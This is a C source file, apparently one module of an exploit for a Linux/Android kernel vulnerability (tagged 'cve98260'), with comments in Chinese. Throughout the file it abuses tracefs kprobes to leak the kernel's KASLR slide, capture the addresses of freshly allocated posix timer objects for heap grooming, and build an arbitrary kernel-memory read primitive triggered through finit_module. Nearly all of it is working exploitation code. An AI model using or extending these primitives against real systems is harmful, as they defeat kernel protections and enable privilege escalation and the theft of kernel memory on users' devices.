/*
 * kprobe.c - nezha/popsicle 的 kprobe 读寄存器法
 *            （调用方按 KO_TIMER_ALLOC_PROBE_OFF != 0 决定是否使用）
 *
 * 与主路径（kmem_cache_alloc tracepoint 的 call_site/ptr）的区别：
 *   - 不解析 raw trace，而是往 kprobe_events 写一条动态插桩，直接抓寄存器。
 *   - slide 从 __arm64_sys_getpid 的 %pc 得到，与 do_timer_create 的内联无关。
 *   - timer 指针从 do_timer_create+<KO_TIMER_ALLOC_PROBE_OFF> 的 %x19 得到（alloc_posix_timer 被内联后，
 *     编译器把返回指针挪进了被调用者保存寄存器 x19）。
 *
 * 启用/清理严格对齐 nezha 的 probe_setup / probe_cleanup：
 *   - 用 rss_stat 的 enable_event 触发器软启用（避免 soft-mode 下直接写 enable 无效）；
 *   - 清理时移除触发器、触发 disable_event 清掉软启用、再删除 kprobe 事件；
 *   - 读 trace 时按线程 id（tid）过滤，避免混入其它进程/线程的记录。
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

/* 必须先包含 kernel_offsets.h：KO_TIMER_ALLOC_PROBE_OFF 在这里定义 */
#include "kernel_offsets.h"

#include "kprobe.h"

#define TRACE_ROOT     "/sys/kernel/tracing"
#define KPROBE_EVENTS  TRACE_ROOT "/kprobe_events"
#define TRACE_TEXT     TRACE_ROOT "/trace"
#define TRACING_ON     TRACE_ROOT "/tracing_on"
#define RSS_ENABLE     TRACE_ROOT "/events/kmem/rss_stat/enable"
#define RSS_TRIGGER    TRACE_ROOT "/events/kmem/rss_stat/trigger"

static int write_file(const char *path, const char *text)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	ssize_t n;
	size_t len = strlen(text);
	if (fd < 0)
		return -1;
	n = write(fd, text, len);
	close(fd);
	return n == (ssize_t)len ? 0 : -1;
}

/* 追加写（触发器文件支持多个 trigger，必须 append） */
static int write_file_append(const char *path, const char *text)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC | O_APPEND);
	ssize_t n;
	size_t len = strlen(text);
	if (fd < 0)
		return -1;
	n = write(fd, text, len);
	close(fd);
	return n == (ssize_t)len ? 0 : -1;
}

/* 生成本进程唯一的 group/event 名，避免与历史残留冲突 */
static void make_names(char *group, size_t gsz, char *event, size_t esz)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	snprintf(group, gsz, "cve98260_%d", (int)getpid());
	snprintf(event, esz, "probe_%ld_%ld", ts.tv_sec, ts.tv_nsec);
}

/* 触发一次 rss_stat（nezha 的 trigger 软启用方式用） */
static void touch_rss(void)
{
	volatile unsigned char *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
					 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (p != MAP_FAILED) {
		p[0] = 1;
		munmap((void *)p, 4096);
	}
}

/*
 * 对齐 nezha probe_setup：写 kprobe 事件 + enable_event 触发器软启用。
 * 中途失败必须回滚：p: 已经写进 kprobe_events 的话，直接返回会让事件
 * 永久挂着（调用方拿不到 group/event，事后也没法拆）。
 */
static int kprobe_enable(const char *group, const char *event,
			 const char *symbol, const char *fetch)
{
	char cmd[512];

	snprintf(cmd, sizeof(cmd), "p:%s/%s %s %s\n", group, event, symbol, fetch);
	if (write_file_append(KPROBE_EVENTS, cmd))
		return -1;

	snprintf(cmd, sizeof(cmd), "enable_event:%s:%s\n", group, event);
	if (write_file_append(RSS_TRIGGER, cmd))
		goto drop_probe;
	if (write_file(RSS_ENABLE, "1\n"))
		goto drop_trigger;
	touch_rss();
	(void)write_file(RSS_ENABLE, "0\n");
	return 0;

drop_trigger:
	snprintf(cmd, sizeof(cmd), "!enable_event:%s:%s\n", group, event);
	(void)write_file_append(RSS_TRIGGER, cmd);
drop_probe:
	snprintf(cmd, sizeof(cmd), "-:%s/%s\n", group, event);
	(void)write_file_append(KPROBE_EVENTS, cmd);
	return -1;
}

/* 对齐 nezha probe_cleanup：移除触发器、触发 disable_event 清软启用、删事件 */
static void kprobe_disable(const char *group, const char *event)
{
	char cmd[256];

	snprintf(cmd, sizeof(cmd), "!enable_event:%s:%s\n", group, event);
	(void)write_file_append(RSS_TRIGGER, cmd);

	snprintf(cmd, sizeof(cmd), "disable_event:%s:%s\n", group, event);
	if (!write_file_append(RSS_TRIGGER, cmd)) {
		if (!write_file(RSS_ENABLE, "1\n")) {
			touch_rss();
			(void)write_file(RSS_ENABLE, "0\n");
		}
		snprintf(cmd, sizeof(cmd), "!disable_event:%s:%s\n", group, event);
		(void)write_file_append(RSS_TRIGGER, cmd);
	}

	snprintf(cmd, sizeof(cmd), "-:%s/%s\n", group, event);
	(void)write_file_append(KPROBE_EVENTS, cmd);
}

/*
 * 把 kprobe_events 里的 "group/event" 字段读进 hits（最多 cap 条），返回条数。
 *
 * 必须先整批读进内存再删：边 fgets 边写同一个文件会读到被截断的内容，
 * 而且 seq_file 不保证 ftell/lseek 可用。上限 16 条，每次运行最多留 1 条。
 */
static int kprobe_list_events(char hits[][96], int cap)
{
	char line[512];
	int n = 0;
	FILE *f = fopen(KPROBE_EVENTS, "r");

	if (!f)
		return -1;
	while (n < cap && fgets(line, sizeof(line), f)) {
		char *s, *e;

		/* 行格式：p:group/event symbol fetch... */
		if ((line[0] != 'p' && line[0] != 'r') || line[1] != ':')
			continue;
		s = line + 2;
		e = s;
		while (*e && *e != ' ' && *e != '\t' && *e != '\n')
			e++;
		if (e == s || (size_t)(e - s) >= sizeof(hits[0]))
			continue;
		memcpy(hits[n], s, (size_t)(e - s));
		hits[n][e - s] = '\0';
		n++;
	}
	fclose(f);
	return n;
}

static int kprobe_delete_events(char hits[][96], int n)
{
	char del[128];
	int i, ok = 0;

	for (i = 0; i < n; i++) {
		snprintf(del, sizeof(del), "-:%s\n", hits[i]);
		if (!write_file_append(KPROBE_EVENTS, del))
			ok++;
	}
	return ok;
}

/*
 * 删掉名字以 prefix 开头的条目，返回条数。
 *
 * 匹配同时看整串 group/event 和最后一个 '/' 之后的 event 名：cve98260_<pid>
 * 是显式分组（前缀在 group 上），sk98260<N> 用默认分组 kprobes/（前缀在
 * event 名上）。
 */
static int kprobe_purge_prefix(const char *prefix)
{
	char hits[16][96], sel[16][96];
	size_t plen = strlen(prefix);
	int n, i, m = 0;

	n = kprobe_list_events(hits, (int)(sizeof(hits) / sizeof(hits[0])));
	if (n <= 0)
		return n;
	for (i = 0; i < n; i++) {
		char *slash = strrchr(hits[i], '/');
		char *name = slash ? slash + 1 : hits[i];

		if (!strncmp(hits[i], prefix, plen) || !strncmp(name, prefix, plen))
			memcpy(sel[m++], hits[i], sizeof(sel[0]));
	}
	return kprobe_delete_events(sel, m);
}

/*
 * 强杀残留：group 形如 cve98260_<pid>。只删 owner 已经不存在的条目 ——
 * pid 是本进程（早先失败留下的），或者 kill(pid, 0) 返回 ESRCH（进程已死）。
 *
 * 这里不能无条件按前缀删：另一个实例可能正在跑（名字只差 pid），删掉它的
 * 探针会直接把对方采集打断。权限不足等无法判定的情况一律保守跳过。
 */
int kprobe_purge_stale(void)
{
	static const char tag[] = "cve98260_";
	const size_t taglen = sizeof(tag) - 1;
	char hits[16][96], sel[16][96];
	int n, i, m = 0;

	n = kprobe_list_events(hits, (int)(sizeof(hits) / sizeof(hits[0])));
	if (n <= 0)
		return n;
	for (i = 0; i < n; i++) {
		char group[96], *slash = strchr(hits[i], '/');
		long pid;
		char *end;

		if (!slash || (size_t)(slash - hits[i]) >= sizeof(group))
			continue;
		memcpy(group, hits[i], (size_t)(slash - hits[i]));
		group[slash - hits[i]] = '\0';
		if (strncmp(group, tag, taglen))
			continue;
		pid = strtol(group + taglen, &end, 10);
		if (end == group + taglen || *end || pid <= 0)
			continue;	/* 不是 cve98260_<正数 pid>，不动 */
		if ((pid_t)pid != getpid()) {
			if (kill((pid_t)pid, 0) == 0)
				continue;	/* owner 还活着 */
			if (errno != ESRCH)
				continue;	/* 判定不了，保守跳过 */
		}
		memcpy(sel[m++], hits[i], sizeof(sel[0]));
	}
	return kprobe_delete_events(sel, m);
}

/* 从 trace 行解析线程 id（形如 "...-<tid>  [<cpu>]"）。失败返回 -1。 */
static long parse_tid(const char *line)
{
	const char *bracket = strchr(line, '[');
	const char *dash;
	char *end;
	long tid;

	if (!bracket)
		return -1;
	dash = bracket;
	while (dash > line && *dash != '-')
		dash--;
	if (*dash != '-')
		return -1;
	tid = strtol(dash + 1, &end, 10);
	if (end == dash + 1 || end > bracket)
		return -1;
	return tid;
}

/* 找 event 的记录，解析 field=0x...；tid < 0 表示不过滤线程。 */
static int kprobe_read_field(const char *event, const char *field, long tid,
			     uint64_t *out)
{
	FILE *f = fopen(TRACE_TEXT, "r");
	char line[1024];
	char event_key[64], field_key[64];

	if (!f)
		return -1;
	snprintf(event_key, sizeof(event_key), "%s:", event);
	snprintf(field_key, sizeof(field_key), "%s=0x", field);

	while (fgets(line, sizeof(line), f)) {
		char *ev = strstr(line, event_key);
		char *pos;
		unsigned long long v;

		if (!ev)
			continue;
		if (tid >= 0 && parse_tid(line) != tid)
			continue;
		pos = strstr(ev, field_key);
		if (!pos)
			continue;
		if (sscanf(pos + strlen(field_key), "%llx", &v) != 1) {
			fclose(f);
			return -1;
		}
		*out = (uint64_t)v;
		fclose(f);
		return 0;
	}
	fclose(f);
	return -1;
}

/* 同 kprobe_read_field，但收集所有匹配值（最多 cap 个）。 */
static int kprobe_read_field_all(const char *event, const char *field, long tid,
				 uint64_t *out, int cap, int *out_n)
{
	FILE *f = fopen(TRACE_TEXT, "r");
	char line[1024], event_key[64], field_key[64];
	int n = 0;

	*out_n = 0;
	if (!f)
		return -1;
	snprintf(event_key, sizeof(event_key), "%s:", event);
	snprintf(field_key, sizeof(field_key), "%s=0x", field);

	while (fgets(line, sizeof(line), f) && n < cap) {
		char *ev = strstr(line, event_key);
		char *pos;
		unsigned long long v;

		if (!ev)
			continue;
		if (tid >= 0 && parse_tid(line) != tid)
			continue;
		pos = strstr(ev, field_key);
		if (!pos)
			continue;
		if (sscanf(pos + strlen(field_key), "%llx", &v) != 1)
			continue;
		out[n++] = (uint64_t)v;
	}
	fclose(f);
	*out_n = n;
	return n > 0 ? 0 : -1;
}

int kprobe_measure_slide(uint64_t *slide_out)
{
	char group[64], event[64];
	uint64_t ip = 0;
	int rc = -1;

	if (!slide_out)
		return -1;
	make_names(group, sizeof(group), event, sizeof(event));
	(void)write_file(TRACING_ON, "0\n");

	if (kprobe_enable(group, event, KO_GETPID_PROBE, KO_GETPID_FETCH))
		goto out;
	(void)write_file(TRACING_ON, "1\n");

	/* 触发一次 getpid，让 kprobe 记录 %pc；slide 全局一致，不过滤线程 */
	(void)syscall(SYS_getpid);

	(void)write_file(TRACING_ON, "0\n");
	if (kprobe_read_field(event, "ip", -1, &ip))
		goto out;

	if (ip < KO_LINK_GETPID || ip - KO_LINK_GETPID >= UINT64_C(0x10000000000)) {
		fprintf(stderr, "[kprobe] bad ip=%#" PRIx64 " (link=%#" PRIx64 ")\n",
			ip, KO_LINK_GETPID);
		goto out;
	}
	*slide_out = ip - KO_LINK_GETPID;
	fprintf(stdout, "[kprobe] getpid ip=%#" PRIx64 " slide=%#" PRIx64 "\n",
		ip, *slide_out);
	rc = 0;

out:
	(void)kprobe_disable(group, event);
	return rc;
}

int kprobe_leak_timer_ptrs(uint64_t *ptrs, int max, int *out_n)
{
	char group[64], event[64], probe[64], fetch[64];
	struct sigevent sev;
	timer_t *ids = NULL;
	long tid;
	int made = 0;
	int rc = -1;

	if (!ptrs || !out_n || max <= 0)
		return -1;
	*out_n = 0;

	ids = calloc((size_t)max, sizeof(*ids));
	if (!ids)
		return -1;
	tid = (long)syscall(SYS_gettid);

	make_names(group, sizeof(group), event, sizeof(event));
	(void)write_file(TRACING_ON, "0\n");

	snprintf(probe, sizeof(probe), "%s%" PRIx64,
		 KO_TIMER_ALLOC_PROBE_NAME, (uint64_t)KO_TIMER_ALLOC_PROBE_OFF);
	snprintf(fetch, sizeof(fetch), "%s%" PRIu64 "%s",
		 KO_TIMER_ALLOC_FETCH_PREFIX, KO_TIMER_ALLOC_FETCH_REG,
		 KO_TIMER_ALLOC_FETCH_SUFFIX);
	if (kprobe_enable(group, event, probe, fetch))
		goto out;
	(void)write_file(TRACING_ON, "1\n");

	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_NONE;
	for (int i = 0; i < max; i++) {
		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &ids[i]))
			break;
		made++;
	}
	fprintf(stdout, "[kprobe] created %d timers\n", made);

	(void)write_file(TRACING_ON, "0\n");
	if (kprobe_read_field_all(event, "timer", tid, ptrs, max, out_n)) {
		fprintf(stderr, "[kprobe] no timer= values read\n");
		goto out;
	}
	rc = 0;

out:
	for (int i = 0; i < made; i++)
		(void)timer_delete(ids[i]);
	free(ids);
	(void)kprobe_disable(group, event);
	return rc;
}

int kprobe_timer_probe_begin(struct kprobe_session *s)
{
	int fd;
	char probe[64], fetch[64];

	if (!s)
		return -1;
	memset(s, 0, sizeof(*s));
	make_names(s->group, sizeof(s->group), s->event, sizeof(s->event));

	/* 上次被强杀留下的 p:cve98260_<pid>/* 先清掉：名字带 pid，pid 复用时
	 * 这些条目就归本进程了，不清会一直堆在 kprobe_events 里。 */
	{
		int purged = kprobe_purge_stale();

		if (purged > 0)
			fprintf(stderr, "[kprobe] purged %d stale probe(s)\n", purged);
	}

	(void)write_file(TRACING_ON, "0\n");
	snprintf(probe, sizeof(probe), "%s%" PRIx64,
		 KO_TIMER_ALLOC_PROBE_NAME, (uint64_t)KO_TIMER_ALLOC_PROBE_OFF);
	snprintf(fetch, sizeof(fetch), "%s%" PRIu64 "%s",
		 KO_TIMER_ALLOC_FETCH_PREFIX, KO_TIMER_ALLOC_FETCH_REG,
		 KO_TIMER_ALLOC_FETCH_SUFFIX);
	if (kprobe_enable(s->group, s->event, probe, fetch))
		return -1;

	/* 清空 trace，只保留之后这次 timer 创建 */
	fd = open(TRACE_TEXT, O_WRONLY | O_CLOEXEC | O_TRUNC);
	if (fd >= 0)
		close(fd);

	(void)write_file(TRACING_ON, "1\n");
	s->active = 1;
	return 0;
}

int kprobe_timer_probe_collect(struct kprobe_session *s, long tid,
			       uint64_t *ptrs, int max, int *out_n)
{
	int rc;

	if (!s || !s->active || !ptrs || !out_n || max <= 0)
		return -1;
	*out_n = 0;

	(void)write_file(TRACING_ON, "0\n");
	rc = kprobe_read_field_all(s->event, "timer", tid, ptrs, max, out_n);
	(void)kprobe_disable(s->group, s->event);
	s->active = 0;
	return rc;
}

int kprobe_timer_probe_abort(struct kprobe_session *s)
{
	if (!s || !s->active)
		return 0;
	(void)write_file(TRACING_ON, "0\n");
	kprobe_disable(s->group, s->event);
	s->active = 0;
	return 0;
}

/*
 * ---- 通用内核读：tracefs kprobe fetcharg ----
 *
 * 对 capable() 挂 kprobe，fetcharg wN=@0x<addr> 让内核在断点命中时代替用户态读
 * 8 字节。只建私有实例 instances/sk98260：只清自己的 buffer，不碰别人的探针和
 * 全局 trace。
 *
 * 触发用 finit_module(-1, "", 0)：may_init_module() 的第一件事就是
 * capable(CAP_SYS_MODULE)，随后返回 EPERM 也无所谓，断点已经命中，调用方
 * 不需要真的加载模块、也不需要 CAP_SYS_MODULE。
 *
 * 必须 euid=0：kprobe_events(0644) 和 instances(0755) 都是 root 的，uid=2000
 * 写进去是 EACCES。
 */
#define KREAD_ALT_ROOT "/sys/kernel/debug/tracing"

/* 实例名和事件名共用这个前缀。实例名必须避开已有实例：mkdir 返回 EEXIST 时
 * 我们按"复用"处理，撞上别人的实例就会读写到对方 buffer；事件名在全局
 * kprobe_events 里同样要唯一。 */
#define KREAD_INST  "sk98260"

static int kread_ready;
static int kread_owned;		/* 实例目录是本进程建的才允许 teardown 删除 */
static int kread_seq;
static char kread_root[128];	/* 选中的 tracefs 根 */
static char kread_dir[160];	/* 私有实例目录 */

#ifndef SYS_finit_module
# ifdef __NR_finit_module
#  define SYS_finit_module __NR_finit_module
# else
#  define SYS_finit_module 273	/* arm64 */
# endif
#endif

/* 有的设备只挂 /sys/kernel/debug/tracing，按 events 目录是否存在挑一个 */
static const char *kread_pick_root(void)
{
	if (!access(TRACE_ROOT "/events", F_OK))
		return TRACE_ROOT;
	if (!access(KREAD_ALT_ROOT "/events", F_OK))
		return KREAD_ALT_ROOT;
	return TRACE_ROOT;
}

static int kread_setup(void)
{
	char path[192];

	if (kread_ready)
		return 0;
	snprintf(kread_root, sizeof(kread_root), "%s", kread_pick_root());
	snprintf(kread_dir, sizeof(kread_dir), "%s/instances/%s",
		 kread_root, KREAD_INST);

	if (mkdir(kread_dir, 0700)) {
		if (errno != EEXIST) {
			fprintf(stdout, "[kread] mkdir %s failed errno=%d\n",
				kread_dir, errno);
			return -1;
		}
		/* 已存在：可能是上次残留，也可能是别人的实例。不声称所有权，
		 * teardown 时不删，避免把并发进程的实例一起端掉。 */
	} else {
		kread_owned = 1;
	}
	snprintf(path, sizeof(path), "%s/buffer_size_kb", kread_dir);
	if (write_file(path, "64")) {
		fprintf(stdout, "[kread] buffer_size_kb failed errno=%d\n", errno);
		goto fail;
	}
	snprintf(path, sizeof(path), "%s/tracing_on", kread_dir);
	if (write_file(path, "1")) {
		fprintf(stdout, "[kread] tracing_on failed errno=%d\n", errno);
		goto fail;
	}
	fprintf(stdout, "[kread] root=%s dir=%s\n", kread_root, kread_dir);
	kread_ready = 1;
	return 0;

fail:
	if (kread_owned) {
		(void)rmdir(kread_dir);
		kread_owned = 0;
	}
	return -1;
}

static int kread_parse(const char *buf, const char *key, uint64_t *out)
{
	const char *p = strstr(buf, key);
	char *end;

	if (!p)
		return -1;
	p += strlen(key);
	*out = strtoull(p, &end, 0);
	return end != p ? 0 : -1;
}

int kread_batch(const uint64_t *addr, int n, uint64_t *out)
{
	char path[224], ev[224], kev[160], trace[192], key[24], spec[1400];
	char evname[64];
	int name, len, fd, ok = -1, fm_errno = 0;
	long fm_rc = 0;
	ssize_t got = -1;
	char *buf;

	if (!addr || !out || n < 1 || n > 32 || kread_setup())
		return -1;
	name = ++kread_seq;
	snprintf(evname, sizeof(evname), "%s%d", KREAD_INST, name);
	snprintf(kev, sizeof(kev), "%s/kprobe_events", kread_root);
	snprintf(trace, sizeof(trace), "%s/trace", kread_dir);
	snprintf(ev, sizeof(ev), "%s/events/kprobes/%s/enable",
		 kread_dir, evname);
	len = snprintf(spec, sizeof(spec), "p:%s capable", evname);
	for (int i = 0; i < n && len < (int)sizeof(spec); i++)
		len += snprintf(spec + len, sizeof(spec) - len, " w%d=@0x%" PRIx64,
				i, addr[i]);
	if (len < (int)sizeof(spec))
		snprintf(spec + len, sizeof(spec) - len, "\n");
	(void)write_file(trace, "\n");
	snprintf(path, sizeof(path), "-:%s\n", evname);
	(void)write_file(kev, path);
	if (write_file(kev, spec)) {
		fprintf(stdout, "[kread] add probe failed errno=%d (%s)\n", errno, kev);
		return -1;
	}
	(void)write_file(ev, "1");
	buf = malloc(1u << 20);
	for (int try = 0; try < 3 && ok; try++) {
		/* 触发 probe：may_init_module() 先 capable(CAP_SYS_MODULE)，
		 * 断点在这里命中；fd=-1 随后返回 EBADF，正常。
		 * 它的 rc/errno 单独存，下面的 errno 属于 open/read。 */
		errno = 0;
		fm_rc = syscall(SYS_finit_module, -1, "", 0);
		fm_errno = errno;
		usleep(2000);
		errno = 0;
		fd = open(trace, O_RDONLY | O_CLOEXEC);
		got = -1;
		if (fd >= 0) {
			if (buf)
				got = read(fd, buf, (1u << 20) - 1);
			close(fd);
		}
		if (!buf || got <= 0)
			continue;
		buf[got] = 0;
		ok = 0;
		for (int i = 0; i < n; i++) {
			snprintf(key, sizeof(key), "w%d=", i);
			if (kread_parse(buf, key, &out[i])) {
				ok = -1;
				break;
			}
		}
		if (ok)
			(void)write_file(trace, "\n");
	}
	if (ok)
		fprintf(stdout,
			"[kread] read/parse failed (finit_module rc=%ld errno=%d, "
			"got=%zd errno=%d dir=%s)\n",
			fm_rc, fm_errno, got, errno, kread_dir);
	free(buf);
	(void)write_file(ev, "0");
	snprintf(path, sizeof(path), "-:%s\n", evname);
	(void)write_file(kev, path);
	return ok;
}

uint64_t kread_u64(uint64_t addr)
{
	uint64_t v = 0;

	return kread_batch(&addr, 1, &v) ? 0 : v;
}

/*
 * 销毁 kread 私有实例：不销毁的话 instances/sk98260 会带着
 * buffer_size_kb=64 + tracing_on=1 一直到重启。
 *
 * 顺带清掉半途被强杀遗留的 sk98260<N> 事件（kread_batch 正常收尾会自己删，
 * 只有被 SIGKILL 才会漏）。这不是本进程建的实例时只做事件清理、不 rmdir，
 * 避免删掉并发进程正在用的目录。
 */
void kread_teardown(void)
{
	if (!kread_ready)
		return;
	(void)kprobe_purge_prefix(KREAD_INST);
	if (kread_owned)
		(void)rmdir(kread_dir);
	kread_ready = 0;
	kread_owned = 0;
}
